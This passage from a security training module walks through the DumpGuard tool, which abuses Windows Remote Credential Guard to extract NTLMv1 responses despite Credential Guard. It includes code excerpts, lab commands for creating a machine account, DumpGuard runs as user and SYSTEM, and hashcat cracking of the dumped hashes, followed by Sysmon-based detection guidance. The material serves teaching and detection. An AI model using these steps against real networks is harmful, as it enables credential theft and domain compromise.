.rdata:0000000180069260 stru_180069260  dd 60h                  ; Length
.rdata:0000000180069260                                         ; DATA XREF: .rdata:_MIDL_STUB_DESC const `anonymous namespace'::NtlmIum_StubDesc↑o
.rdata:0000000180069264                 dd 45527AE0h            ; InterfaceId.SyntaxGUID.Data1
.rdata:0000000180069268                 dw 2A7Dh                ; InterfaceId.SyntaxGUID.Data2
.rdata:000000018006926A                 dw 4CECh                ; InterfaceId.SyntaxGUID.Data3
.rdata:000000018006926C                 db 0B2h, 14h, 73h, 9Fh, 41h, 59h, 0C3h, 92h; InterfaceId.SyntaxGUID.Data4
.rdata:0000000180069274                 dw 1                    ; InterfaceId.SyntaxVersion.MajorVersion
.rdata:0000000180069276                 dw 0                    ; InterfaceId.SyntaxVersion.MinorVersion
.rdata:0000000180069278                 dd 8A885D04h            ; TransferSyntax.SyntaxGUID.Data1
.rdata:000000018006927C                 dw 1CEBh                ; TransferSyntax.SyntaxGUID.Data2
.rdata:000000018006927E                 dw 11C9h                ; TransferSyntax.SyntaxGUID.Data3
.rdata:0000000180069280                 db 9Fh, 0E8h, 8, 0, 2Bh, 10h, 48h, 60h; TransferSyntax.SyntaxGUID.Data4
.rdata:0000000180069288                 dw 2                    ; TransferSyntax.SyntaxVersion.MajorVersion
.rdata:000000018006928A                 dw 0                    ; TransferSyntax.SyntaxVersion.MinorVersion
.rdata:000000018006928C                 db 4 dup(0)
.rdata:0000000180069290                 dq 0                    ; DispatchTable
.rdata:0000000180069298                 dd 0                    ; RpcProtseqEndpointCount
.rdata:000000018006929C                 db 4 dup(0)
.rdata:00000001800692A0                 dq 0                    ; RpcProtseqEndpoint
.rdata:00000001800692A8                 dq 0                    ; Reserved
.rdata:00000001800692B0                 dq offset ?NtlmIum_ProxyInfo@?A0x073a2221@@3U_MIDL_STUBLESS_PROXY_INFO@@B; InterpreterInfo ; _MIDL_STUBLESS_PROXY_INFO const `anonymous namespace'::NtlmIum_ProxyInfo
.rdata:00000001800692B8                 dd 2000000h             ; Flags
.rdata:00000001800692BC                 db 4 dup(0)
```

Thus, we can conclude that when Credential Guard is enabled, a call to `msv1_0!NtlmCredIsoIum::CalculateNtResponse` ultimately triggers `lsaiso!NtlmIumCalculateNtResponse` inside `LsaIso.exe` in VTL1.


# Credential Guard Attacks & Detections - Part 1
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-EMPWS</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **DumpGuard.exe**: `C:\Users\jake\Desktop\DumpGuard\DumpGuard.exe`
- **PowerMad.ps1**: `C:\Users\jake\Desktop\PowerMad.ps1`
- **PsExec64.exe**: `C:\Users\jake\Desktop\SysinternalsSuite\PsExec64.exe`

---

As discussed earlier in this module, on systems where Credential Guard is not enabled, an interactive logon causes the user’s credential material to be passed to the LSA. The LSA then stores credentials and derived secrets in a global `lsasrv.dll` structure named `LogonSessionList`. This structure is the classic target for tools such as Mimikatz, which pattern scan the memory of the running LSA process to recover plaintext passwords and NT hashes. Microsoft’s initial mitigation was [Protected Process Light (PPL)](https://www.100daysofredteam.com/p/quick-introduction-to-protected-processes-protected-process-light-red-team), which blocks untrusted user-mode applications from obtaining readable handles to `lsass.exe`. However, PPL has been bypassed via both user-mode and kernel-mode methods, including [PPL downgrade attacks](https://blog.cyberadvisors.com/technical-blog/blog/credential-dumping-protections-part-2-bypass-lsa-protection).

In the previous section, we saw how `LsaIso.exe` acts as the guardian of secrets inside an isolated environment that is not accessible to the kernel or to processes in the normal world. The practical result is that the LSA no longer keeps credentials and derived keys in plaintext. Instead, it stores them in an encrypted form that only the Isolated LSA can decrypt, using the per-session key maintained by the Secure Kernel.

### Abusing Remote Credential Guard (RCG): DumpGuard 

[Remote Credential Guard (RCG)](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard?tabs=intune) is a legitimate Microsoft feature intended to address the [Kerberos double-hop issue](https://angelica.gitbook.io/hacktricks/windows-hardening/active-directory-methodology/kerberos-double-hop-problem).

RCG relies on two Microsoft protocols. [MS-RDPEAR](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rdpear/2379443a-7f62-4945-a5ff-8eff15d265ce) enables credentials to be used over an RDP session without exposing those credentials or their derived keys to the remote system. [MS-CSSP](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-cssp/e36b36f6-edf4-4df1-9905-9e53b7d7c7b7) allows the client to securely delegate credentials to the remote host. The goal is to prevent credential theft: the remote machine can authenticate on the user’s behalf without ever possessing the user’s keys.

This [article by Valdemar Carøe from SpecterOps](https://specterops.io/blog/2025/10/23/catching-credential-guard-off-guard/) highlights an interesting behavior in RCG. The same redirection mechanism can also be used as a pathway into Credential Guard.

The article walks through the background work and research that led to the development of [DumpGuard](https://github.com/bytewreck/DumpGuard), a tool that abuses RCG. By simulating a remote host using a machine account created in the domain, the tool triggers the redirection channel from the target machine itself, effectively bypassing the loopback check. It fully reimplements the server-side of the Terminal Services (TS) SSP to recover the Kerberos session key, which is normally not accessible through public APIs, allowing it to decrypt the redirected credentials stored in the `AuthInfo` field. With those credentials, it directly invokes the `NtlmCredIsoRemote` interface of `lsaiso.exe` in VTL1 using a fixed challenge, obtaining an NTLMv1 response that precomputed rainbow tables can convert into an NT hash within seconds. This is not a traditional Credential Guard bypass. Instead, it leverages RCG exactly as intended, while posing as a legitimate RDP server.

Although complex, the article is extremely thorough and goes deep into how DumpGuard works, so you are encouraged to read it. For that reason, we will not dive into the implementation details here, but the following is a high-level breakdown of how it operates.

In [Program.cs](https://github.com/bytewreck/DumpGuard/blob/a3e99e0f4afec746aa0d542b6a7fc336e371e9cc/DumpGuard/Program.cs#L86), DumpGuard starts by parsing its arguments and enforcing a `/key:value` format, then branches into two main paths: `self` (target the current user context) and `all` (attempt to cover multiple sessions). This split drives everything that follows. Either the tool performs a single authentication chain and extracts one artifact, or it implements enumeration and impersonation logic to repeat the same action across multiple users. Enumerating and impersonating all authenticated users on the system in order to recover their NTLMv1 material requires `SYSTEM` privileges. Extracting the current user’s NTLMv1 material does not require elevated privileges.

```cs
 static void Main(string[] args)
{
    var arguments = args.Select(s =>
    {
        if (!s.Contains(':'))
            throw new ArgumentException($"Invalid arg format: '{s}'. Expected format: '/<key>:<value>'.");

        return s.Split(':');
    }).ToDictionary(p => p[0], p => p[1]);

    if (!arguments.TryGetValue("/mode", out string mode))
        Console.WriteLine("Please provide a mode with the /mode:[self|all] parameter.");
    else
    {
        switch (mode)
        {
            case "self":
                DumpCredentialRemoteCredentialGuard(arguments);
                break;

            case "all":
                DumpCredentialsAll(arguments);
                break;

            // <SNIP>
        }
    }
}
```

#### `/mode:self`

Inside [IsCredentialGuardEnabled](https://github.com/bytewreck/DumpGuard/blob/a3e99e0f4afec746aa0d542b6a7fc336e371e9cc/DumpGuard/Program.cs#L72), DumpGuard includes a Credential Guard detection check through WMI by querying the `root\Microsoft\Windows\DeviceGuard` namespace and the `Win32_DeviceGuard.SecurityServicesRunning` field. This is a useful behavioral IoC because very few legitimate tools query that specific namespace in an authentication or LSA-related context.

```cs
public static bool IsCredentialGuardEnabled()
{
    using (var searcher = new ManagementObjectSearcher(@"root\Microsoft\Windows\DeviceGuard", "SELECT * FROM Win32_DeviceGuard"))
    {
        foreach (ManagementBaseObject query_object in searcher.Get())
        {
            if (((uint[])query_object["SecurityServicesRunning"]).Any(v => v == 1))
                return true;
        }

        return false;
    }
}
```

When the mode is set to `self`, DumpGuard requires explicit credentials (`domain`/`user`/`pass`) and handles a practical case: if no SPN is provided, it attempts to derive a `HOST/...` SPN from a machine account name (suffixed with `$`). This allows the tool to build a target that is compatible with an SSPI/CredSSP flow, where a `TargetName` in SPN form is required.

```cs
static void DumpCredentialRemoteCredentialGuard(Dictionary<string, string> arguments)

  // <SNIP>

    if (!arguments.TryGetValue("/spn", out string spn))
        spn = string.Empty;

    if (string.IsNullOrEmpty(spn))
        spn = username.EndsWith("$") ? $"HOST/{username.TrimEnd('$').ToUpperInvariant()}" : spn;

    if (string.IsNullOrEmpty(spn))
        throw new Exception("No viable target was defined...");

    // <SNIP>
```

Within the same function, the tool then instantiates two components: a `TssspServer`, which emulates the server role during the CredSSP/TSSSP exchange, and a `TssspClient`, which drives the client-side SSPI calls. The key tradecraft is that the tool recreates a local authenticated conversation between client and server to trigger the generation of useful credential material.

```cs
// <SNIP>

var server = new TssspServer(domain, username, password, salt);

using (var client = new TssspClient(server))
{
    if (!client.AcquireCredentialHandle())
        throw new Exception("Failed to acquire TSSSP credential handle");

// <SNIP>
```

On the client side ([TssspClient.cs](https://github.com/bytewreck/DumpGuard/blob/a3e99e0f4afec746aa0d542b6a7fc336e371e9cc/DumpGuard/Tsssp/TssspClient.cs#L30)), [AcquireCredentialHandle()](https://github.com/bytewreck/DumpGuard/blob/a3e99e0f4afec746aa0d542b6a7fc336e371e9cc/DumpGuard/Tsssp/TssspClient.cs#L74) calls the [AcquireCredentialsHandle](https://learn.microsoft.com/en-us/windows/win32/secauthn/acquirecredentialshandle--general) Win32 API against the `TSSSP` (CredSSP) security package in outbound mode, passing a [CREDSSP_CRED_EX](https://github.com/tpn/winsdk-10/blob/9b69fd26ac0c7d0b83d378dba01080e93349c2ed/Include/10.0.16299.0/um/credssp.h#L71-L77) structure with the `CREDSSP_FLAG_REDIRECT` (`0x00000001`) flag set. This flag is central to Remote Credential Guard’s positioning because it forces the flow into a credential redirection and remote-credential mode, rather than handling local secrets in plaintext.

```cs
public bool AcquireCredentialHandle()
{
    var credsspex = new CREDSSP_CRED_EX
    {
        Type = CREDSSP_SUBMIT_TYPE.CredsspCredEx,
        Version = Credssp.CREDSSP_CRED_EX_VERSION,
        Flags = Credssp.CREDSSP_FLAG_REDIRECT
    };

    credsspex.Cred.Type = CREDSSP_SUBMIT_TYPE.CredsspSubmitBufferBoth;

    const uint SECPKG_CRED_OUTBOUND = 2;

    return Interop.AcquireCredentialsHandle(null, "TSSSP", SECPKG_CRED_OUTBOUND, IntPtr.Zero,
        credsspex.ToRawBytes(), IntPtr.Zero, IntPtr.Zero, ref Credential, out SEC_INT expiry) >= 0;
}
```

Back in `DumpCredentialRemoteCredentialGuard`, once the handle is obtained, DumpGuard drives an SSPI negotiation loop: the client calls [InitializeSecurityContext](https://learn.microsoft.com/en-us/windows/win32/secauthn/initializesecuritycontext--general), the server responds through [AcceptSecurityContext](https://learn.microsoft.com/en-us/windows/win32/api/sspi/nf-sspi-acceptsecuritycontext), and the client then feeds the server’s output back as its next input, repeating the exchange until the handshake completes. This flow matches the SSPI sequence described by SpecterOps: `AcquireCredentialsHandle`, followed by a loop of `InitializeSecurityContext` and `AcceptSecurityContext` calls until completion.

```cs
// <SNIP>

var client_finished = false;
var server_finished = false;

while (!client_finished && !server_finished)
{
    client_finished = client.InitializeSecurityContext(spn, client_input, ref client_output);
    server_finished = server.AcceptSecurityContext(client_output.GetBuffer(0), out byte[] server_output);

    if (server_output != null)
        client_input.SetBuffer(0, server_output);
}

// <SNIP>
```

The `TssspServer` ([TssspServer.cs](https://github.com/bytewreck/DumpGuard/blob/a3e99e0f4afec746aa0d542b6a7fc336e371e9cc/DumpGuard/Tsssp/TssspServer.cs#L34)) server component decodes CredSSP ASN.1 objects (`TsRequest`) in [AcceptSecurityContext](https://github.com/bytewreck/DumpGuard/blob/a3e99e0f4afec746aa0d542b6a7fc336e371e9cc/DumpGuard/Tsssp/TssspServer.cs#L26) and processes the relevant fields and flags (`NegoTokens`, `PubKeyAuth`, `AuthInfo`). From a tradecraft perspective, this means DumpGuard does not simply call SSPI APIs; it also implements part of the protocol logic itself, including decoding, validation, and response construction.

```cs
public bool AcceptSecurityContext(byte[] input, out byte[] output)
{
  // <SNIP>

  if (TsRequest.Flags.HasFlag(TSRequestFlags.NegoTokens))
  {

  // <SNIP>

  if (TsRequest.Flags.HasFlag(TSRequestFlags.PubKeyAuth))
  {       
    
  // <SNIP>

  if (TsRequest.Flags.HasFlag(TSRequestFlags.AuthInfo))

  // <SNIP>             

```

Still in [AcceptSecurityContext](https://github.com/bytewreck/DumpGuard/blob/a3e99e0f4afec746aa0d542b6a7fc336e371e9cc/DumpGuard/Tsssp/TssspServer.cs#L26), the `TssspServer` component parses CredSSP ASN.1 messages (`TsRequest`) and handles the key fields and flags (`NegoTokens`, `PubKeyAuth`, `AuthInfo`). From a tradecraft standpoint, this shows that DumpGuard is not limited to invoking SSPI APIs. It also reimplements part of the protocol logic, including message decoding, validation, and response generation.

```cs
// <SNIP>

using (var cert = new X509Certificate2(Program.RcgTest_SelfSignedCert.Skip(4).ToArray()))
{
    if (TsRequest.Version <= 4)
    {
        if (!public_key.SequenceEqual(cert.GetPublicKey()))
            throw new Exception("The client pubkey auth contained an incorrect public key");

        if (TsRequest.Version > 1)
            public_key_auth[0] += 1;
        else
        {
            var increment = BitConverter.GetBytes(BitConverter.ToUInt32(public_key_auth, 0) + 1);
            Array.Copy(increment, public_key_auth, increment.Length);
        }
    }
    else
    {
        if (!public_key.SequenceEqual(CalculateBindingHash(TsRequest.ClientNonce.ToBytes(), cert.GetPublicKey(), true)))
            throw new Exception("The client pubkey auth contained a hash for an incorrect public key");

        public_key_auth = CalculateBindingHash(TsRequest.ClientNonce.ToBytes(), cert.GetPublicKey(), false);
    }
}

// <SNIP>
```

The turning point is `AuthInfo`: the server decrypts `AuthInfo`, decodes [TsCredentials](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-cssp/94a1ab00-5500-42fd-8d3d-7a84e6c2cf03), enforces the `RemoteGuard` type, and then inspects [TsRemoteGuardCreds](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-cssp/7ef8229c-44ea-4c1b-867f-00369b882b38) along with its supplemental credentials. It specifically extracts the blob where `PackageName == "NTLM"` and stores it in `NtlmCredBuffer`. In other words, the tool is designed to recover a container of redirected (remote) credentials rather than dumping raw secrets directly from LSASS.

```cs
// <SNIP>

if (TsCredentials.CredType != TSCREDENTIAL_TYPE.RemoteGuard)
    throw new Exception($"Received unexpected credential type: {TsCredentials.CredType}");

using (var TsRemoteGuardCredsWrapper = Interop.DecodeObject<TSRemoteGuardCreds>(TsCredentials.Credentials.ToBytes(), TS_ASN1_PDU.TsRemoteGuardCreds))
{
    var TsRemoteGuardCreds = TsRemoteGuardCredsWrapper.Object;

    if (!TsRemoteGuardCreds.Flags.HasFlag(TSRemoteGuardCredsFlags.SupplementalCreds))
        throw new Exception("TsRemoteGuardCreds does not have any supplemental credentials");

    foreach (var supplemental_cred in TsRemoteGuardCreds.SupplementalCreds.ParseList())
    {
        if (Encoding.Unicode.GetString(supplemental_cred.PackageName.ToBytes()).Equals("NTLM"))
            NtlmCredBuffer = supplemental_cred.CredBuffer.ToBytes();
    }
}

// <SNIP>
```

On the client side (`TssspClient.cs`), DumpGuard verifies inside [CallPackageLayer1](https://github.com/bytewreck/DumpGuard/blob/a3e99e0f4afec746aa0d542b6a7fc336e371e9cc/DumpGuard/Tsssp/TssspClient.cs#L125-L132), that the retrieved NTLM buffer actually represents a `REMOTE` credential, not a local credential format. This check matters because it confirms that the rest of the pipeline is explicitly built around a Remote Credential Guard redirection chain, not a traditional credential extraction approach.

```cs
public bool CallPackageLayer1(byte[] input, out byte[] output)
{
    output = null;

    var ntlm_cred_header = input.ToStruct<MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER>();

    if (ntlm_cred_header.Version != MSV1_0_CRED_VERSION.REMOTE)
        throw new Exception("NTLM supplemental credential is not inteded for remote credential redirection");

        // <SNIP>
```

Finally, the last block here builds and executes an "NTLM calculation" request through the Remote Credential Guard interface (via `NtlmCredIsoRemote`) to obtain an NT response (NTLMv1) without ever opening a handle to `lsass.exe`.

DumpGuard then calls into `NtlmCredIsoRemote` by constructing an input where `CallId` is set to `RemoteCallNtlmCalculateNtResponse`. It provides a pointer to an NT challenge along with an `MSV1_0_REMOTE_ENCRYPTED_SECRETS` wrapper. The intent is not to retrieve a secret but to request a computation, specifically an NTLMv1 response, through an interface meant to operate on protected secrets. The challenge value used is `1122334455667788`.

The input is then serialized with `Interop.NtlmEncodeCredIsoRemoteInput`, prefixed with a `NtlmCredIsoRemoteHeader` (sequence `0x1234`), and sent through `CallPackageLayer2`. When a reply returns, DumpGuard validates the header (`AlwaysOne == 1` and a matching sequence), decodes the payload via `Interop.NtlmDecodeCredIsoRemoteOutput`, and checks `CallId` plus `Status == 0`. If everything matches, it extracts the computed bytes from `output_params.NtResponse.Data`, returning the final NTLMv1 NT response.

```cs
var nt_challenge = new byte[] { 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88 };
var nt_challenge_handle = GCHandle.Alloc(nt_challenge, GCHandleType.Pinned);

// <SNIP>

    var input_params = new NtlmCredIsoRemoteInput_CalculateNtResponse();
    input_params.CallId = RemoteGuardCallId.RemoteCallNtlmCalculateNtResponse;
    input_params.NtChallenge = nt_challenge_handle.AddrOfPinnedObject();
    input_params.Credential = remote_secrets_ptr;

// <SNIP>

    if (Interop.NtlmEncodeCredIsoRemoteInput(ref input_params, out var encoded_ptr, out var encoded_size))
    {
        var encoded_header = new NtlmCredIsoRemoteHeader(0x1234);
        var encoded_header_bytes = encoded_header.ToRawBytes();

        var encoded_params = new byte[encoded_header_bytes.Length + encoded_size];
        Array.Copy(encoded_header_bytes, encoded_params, encoded_header_bytes.Length);
        Marshal.Copy(encoded_ptr, encoded_params, encoded_header_bytes.Length, encoded_size);

        if (CallPackageLayer2(encoded_params, out byte[] response))
        {
            var decoded_header = response.ToStruct<NtlmCredIsoRemoteHeader>();

            if (decoded_header.AlwaysOne == 1 && decoded_header.Sequence == 0x1234)
            {
                var decoded_params = response.Skip(Marshal.SizeOf<NtlmCredIsoRemoteHeader>()).ToArray();

                if (Interop.NtlmDecodeCredIsoRemoteOutput(decoded_params, decoded_params.Length, out var output_params_ptr))
                {
                    var output_params = Marshal.PtrToStructure<NtlmCredIsoRemoteOutput_CalculateNtResponse>(output_params_ptr);

                    if (output_params.CallId == RemoteGuardCallId.RemoteCallNtlmCalculateNtResponse && output_params.Status == 0)
                    {
                        output = output_params.NtResponse.Data;
                        return true;
                    }
                }
            }
        }
    }
```
 
#### `/mode:all`

When the mode is set to `/mode:all`, DumpGuard implements a multi-identity workflow: it requires `SYSTEM` privileges, iterates over processes, opens and duplicates their access tokens, and then impersonates and re-runs the `self` path under each security context. Alternatively, if the user does not provide credentials for the RCG path, it falls back to an `MSV1_0` route (`MICROSOFT_AUTHENTICATION_PACKAGE_V1_0`) by enumerating logon session LUIDs via [LsaEnumerateLogonSessions](https://learn.microsoft.com/en-us/windows/win32/api/ntsecapi/nf-ntsecapi-lsaenumeratelogonsessions) and [LsaGetLogonSessionData](https://learn.microsoft.com/en-us/windows/win32/api/ntsecapi/nf-ntsecapi-lsagetlogonsessiondata), then calling `MsV1_0Lm20GetChallengeResponse`. Together, these two branches illustrate two distinct tradecraft families: "RCG/redirection" versus "MSV1_0 challenge-response".

```cs
if (!WindowsIdentity.GetCurrent().IsSystem)
    Console.WriteLine("Must run as SYSTEM to dump all.");
else if (arguments.ContainsKey("/domain") && arguments.ContainsKey("/username") && arguments.ContainsKey("/password"))
    DumpCredentialsRemoteCredentialGuardAll(arguments);
else
    DumpCredentialsMicrosoftV1All();

// Impersonation
Interop.DuplicateToken(token_handle, 2 /* SecurityImpersonation */, out duplicated_token);
Interop.ImpersonateLoggedOnUser(duplicated_token);
try { action?.Invoke(); } finally { Interop.RevertToSelf(); }
```

The tool can be tested as follows on `ACADEMY-CATA-EMPWS`. First, `PowerMad.ps1` can be used to create a machine account with the command below. In this example, we create the `HTBtest$` computer account and set its password to `Password123`.

> By default, an unprivileged user can create up to 10 machine accounts. This limit is controlled by the domain attribute `ms-DS-MachineAccountQuota`.

```powershell
PS C:\Users\jake\Desktop> . .\Powermad.ps1

PS C:\Users\jake\Desktop> New-MachineAccount -MachineAccount HTBtest -Password (ConvertTo-SecureString Password123 -AsPlainText -Force)
[+] Machine account HTBtest added
```

In the context of the domain user `AGROCORP\jake`, the tool can be executed without any special privileges and it will return `jake`'s NTLMv1 hash:

```shell
C:\Users\jake\Desktop\DumpGuard>DumpGuard.exe /mode:self /domain:agrocorp.local /username:HTBtest$ /password:Password123
AGROCORP\jake::EMP-WS-01::337A967DE8131394818B669F0C1AB09613F170FDA92E9BB3:1122334455667788
```

After obtaining `NT AUTHORITY\SYSTEM` privileges (for example, via `PsExec`), you can dump the NTLMv1 hashes of all users currently authenticated on the system. To trigger authentication for `AGROCORP\Administrator` on `ACADEMY-CATA-EMPWS`, you can initiate an RDP session using that account from `ACADEMY-CATA-AGROCORPDC`.

```shell
C:\Users\jake\Desktop\DumpGuard>whoami
nt authority\system

C:\Users\jake\Desktop\DumpGuard>DumpGuard.exe /mode:all
AGROCORP\Administrator::EMP-WS-01::E8BAF7B624E4B4A1C6F1CC39F33A7991F0B785F2E065D907:1122334455667788
AGROCORP\jake::EMP-WS-01::337A967DE8131394818b669f0c1ab09613f170fda92e9bb3:1122334455667788
```

These hashes can then be cracked offline using Hashcat:

```shell
hashcat -m 5500 -a 0 hash_fixed.txt /usr/share/wordlists/rockyou.txt

AGROCORP\Administrator::EMP-WS-01:1122334455667788:e8baf7b624e4b4a1c6f1cc39f33a7991f0b785f2e065d907:1122334455667788:Welcome1
AGROCORP\jake::EMP-WS-01:1122334455667788:337a967de8131394818b669f0c1ab09613f170fda92e9bb3:1122334455667788:StrongPassword123
```
---
## Detection Opportunities

In `self` mode only, `DumpGuard` must communicate with the Domain Controller and resolve its fully qualified domain name (FQDN). This activity triggers Sysmon Event IDs `3` and `22`:

```powershell
PS C:\>  Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=22} -MaxEvents 1 | ? { $_.Message -match 'AGROCORP-DC.AGROCORP.local' } | Format-List TimeCreated, Message

TimeCreated : 4/25/2026 9:00:03 PM
Message     : Dns query:
              RuleName: -
              UtcTime: 2026-04-26 04:00:02.283
              ProcessGuid: {52ff3419-8dc1-69ed-0e08-000000001c00}
              ProcessId: 2600
              QueryName: AGROCORP-DC.AGROCORP.local
              QueryStatus: 0
              QueryResults: dead:beef::bac7:84be:d206:c7ac;::ffff:10.129.239.72;
              Image: C:\Users\jake\Desktop\DumpGuard\DumpGuard.exe
              User: AGROCORP\jake
```

In this mode, `DumpGuard` initiates two consecutive TCP connections, first to port `389` (LDAP) and then to port `88` (Kerberos).

```powershell
PS C:\> Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=3} -MaxEvents 20 | ? { $_.Message -match 'DumpGuard' } | Format-List TimeCreated, Message


TimeCreated : 4/25/2026 9:00:04 PM
Message     : Network connection detected:
              RuleName: technique_id=T1021,technique_name=Remote Services
              UtcTime: 2026-04-26 04:00:02.626
              ProcessGuid: {52ff3419-8dc1-69ed-0e08-000000001c00}
              ProcessId: 2600
              Image: C:\Users\jake\Desktop\DumpGuard\DumpGuard.exe
              User: AGROCORP\jake
              Protocol: tcp
              Initiated: true
              SourceIsIpv6: true
              SourceIp: dead:beef:0:0:3cf4:fafc:1a3b:c6f9
              SourceHostname: -
              SourcePort: 51814
              SourcePortName: -
              DestinationIsIpv6: true
              DestinationIp: dead:beef:0:0:bac7:84be:d206:c7ac
              DestinationHostname: -
              DestinationPort: 88
              DestinationPortName: -

TimeCreated : 4/25/2026 9:00:03 PM
Message     : Network connection detected:
              RuleName: technique_id=T1036,technique_name=Masquerading
              UtcTime: 2026-04-26 04:00:02.253
              ProcessGuid: {52ff3419-8dc1-69ed-0e08-000000001c00}
              ProcessId: 2600
              Image: C:\Users\jake\Desktop\DumpGuard\DumpGuard.exe
              User: AGROCORP\jake
              Protocol: tcp
              Initiated: true
              SourceIsIpv6: true
              SourceIp: dead:beef:0:0:3cf4:fafc:1a3b:c6f9
              SourceHostname: -
              SourcePort: 51813
              SourcePortName: -
              DestinationIsIpv6: true
              DestinationIp: dead:beef:0:0:bac7:84be:d206:c7ac
              DestinationHostname: -
              DestinationPort: 389
              DestinationPortName: -
```

However, in both `self` and `all` modes, you will also observe an `lsass.exe` handle operation involving `DumpGuard.exe`.

```powershell
PS C:\Windows\system32> Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=10} -MaxEvents 20 | ? { $_.Message -match '\\lsass\.exe' } | Format-List TimeCreated, Message


TimeCreated : 4/25/2026 9:06:50 PM
Message     : Process accessed:
              RuleName: -
              UtcTime: 2026-04-26 04:06:50.153
              SourceProcessGUID: {52ff3419-7eef-69eb-0e00-000000001c00}
              SourceProcessId: 712
              SourceThreadId: 3664
              SourceImage: C:\Windows\system32\lsass.exe
              TargetProcessGUID: {52ff3419-8f59-69ed-1608-000000001c00}
              TargetProcessId: 2292
              TargetImage: C:\Users\jake\Desktop\DumpGuard\DumpGuard.exe
              GrantedAccess: 0x1478
              CallTrace: C:\Windows\SYSTEM32\ntdll.dll+9d407|C:\Windows\system32\lsasrv.dll+c52e|C:\Windows\system32\lsasrv.dll+c94c|C:\Windows\system32\lsasrv.dll
              +cd1b|C:\Windows\SYSTEM32\SspiSrv.dll+1a82|C:\Windows\System32\RPCRT4.dll+796e3|C:\Windows\System32\RPCRT4.dll+dd77b|C:\Windows\System32\RPCRT4.dll+5
              d11c|C:\Windows\System32\RPCRT4.dll+5a278|C:\Windows\System32\RPCRT4.dll+3a416|C:\Windows\System32\RPCRT4.dll+39d68|C:\Windows\System32\RPCRT4.dll+48
              87f|C:\Windows\System32\RPCRT4.dll+47c88|C:\Windows\System32\RPCRT4.dll+47271|C:\Windows\System32\RPCRT4.dll+46cde|C:\Windows\System32\RPCRT4.dll+4b3
              b2|C:\Windows\SYSTEM32\ntdll.dll+20330|C:\Windows\SYSTEM32\ntdll.dll+52f26|C:\Windows\System32\KERNEL32.DLL+17034|C:\Windows\SYSTEM32\ntdll.dll+52651
              SourceUser: NT AUTHORITY\SYSTEM
              TargetUser: NT AUTHORITY\SYSTEM

TimeCreated : 4/25/2026 9:06:50 PM
Message     : Process accessed:
              RuleName: -
              UtcTime: 2026-04-26 04:06:50.137
              SourceProcessGUID: {52ff3419-7eef-69eb-0e00-000000001c00}
              SourceProcessId: 712
              SourceThreadId: 3664
              SourceImage: C:\Windows\system32\lsass.exe
              TargetProcessGUID: {52ff3419-8f59-69ed-1608-000000001c00}
              TargetProcessId: 2292
              TargetImage: C:\Users\jake\Desktop\DumpGuard\DumpGuard.exe
              GrantedAccess: 0x1478
              CallTrace: C:\Windows\SYSTEM32\ntdll.dll+9d407|C:\Windows\system32\lsasrv.dll+c52e|C:\Windows\system32\lsasrv.dll+c94c|C:\Windows\system32\lsasrv.dll
              +cd1b|C:\Windows\SYSTEM32\SspiSrv.dll+1a82|C:\Windows\System32\RPCRT4.dll+796e3|C:\Windows\System32\RPCRT4.dll+dd77b|C:\Windows\System32\RPCRT4.dll+5
              d11c|C:\Windows\System32\RPCRT4.dll+5a278|C:\Windows\System32\RPCRT4.dll+3a416|C:\Windows\System32\RPCRT4.dll+39d68|C:\Windows\System32\RPCRT4.dll+48
              87f|C:\Windows\System32\RPCRT4.dll+47c88|C:\Windows\System32\RPCRT4.dll+47271|C:\Windows\System32\RPCRT4.dll+46cde|C:\Windows\System32\RPCRT4.dll+4b3
              b2|C:\Windows\SYSTEM32\ntdll.dll+20330|C:\Windows\SYSTEM32\ntdll.dll+52f26|C:\Windows\System32\KERNEL32.DLL+17034|C:\Windows\SYSTEM32\ntdll.dll+52651
              SourceUser: NT AUTHORITY\SYSTEM
              TargetUser: NT AUTHORITY\SYSTEM

```

If you inspect the offset at `C:\Windows\SYSTEM32\ntdll.dll+9d407` (address `0x18009d407`) in IDA, you can see that it corresponds to the `NtOpenProcess` system service stub:

```text
.text:000000018009D405
.text:000000018009D405 loc_18009D405:                          ; CODE XREF: NtOpenProcess+10↑j
.text:000000018009D405                 int     2Eh             ; DOS 2+ internal - EXECUTE COMMAND
.text:000000018009D405                                         ; DS:SI -> counted CR-terminated command string
.text:000000018009D407                 retn
.text:000000018009D407 NtOpenProcess   endp
.text:000000018009D407
```

This indicates that `lsass.exe` opened a handle to `DumpGuard.exe` via `NtOpenProcess`, with an access mask of `0x1478`, which is the sum of the following process rights:

- `0x1000` = `PROCESS_QUERY_LIMITED_INFORMATION`
- `0x0400` = `PROCESS_QUERY_INFORMATION`
- `0x0040` = `PROCESS_DUP_HANDLE`
- `0x0020` = `PROCESS_VM_WRITE`
- `0x0010` = `PROCESS_VM_READ`
- `0x0008` = `PROCESS_VM_OPERATION`

`DumpGuard.exe` triggers SSPI/LSA operations, notably through the TSSSP/CredSSP security package, by calling LSA APIs. This causes the corresponding server-side logic to execute inside `lsass.exe` (i.e., the `lsasrv.dll` and `SspiSrv.dll` stack over RPC, which explains the call trace). In this client-to-server model, LSASS may need to open the caller process (`DumpGuard.exe`) through `NtOpenProcess` to properly service the request, associate the client-side context, marshal and return buffers, duplicate handles, or perform operations related to the client process's memory and object handles.

Correlating these three telemetry signals (Sysmon Event IDs `3`, `10`, and `22`) provides strong confidence that a tool such as `DumpGuard` was executed.


# Credential Guard Attacks & Detections - Part 2
---

<div class="card bg-light">
    <div class="card-body">
